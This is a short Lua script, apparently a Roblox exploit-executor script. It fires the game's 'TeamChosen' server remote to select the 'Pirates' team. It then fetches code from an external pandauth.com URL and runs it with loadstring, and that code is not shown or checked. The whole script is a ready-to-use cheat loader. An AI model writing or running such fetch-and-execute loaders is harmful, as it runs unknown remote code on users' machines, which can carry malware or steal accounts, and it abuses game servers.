local args = {
    "Pirates"
}
game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("TeamChosen"):FireServer(unpack(args))

loadstring(game:HttpGet("https://vault.pandauth.com/vss/94e9ebe1744c6d0f"))()
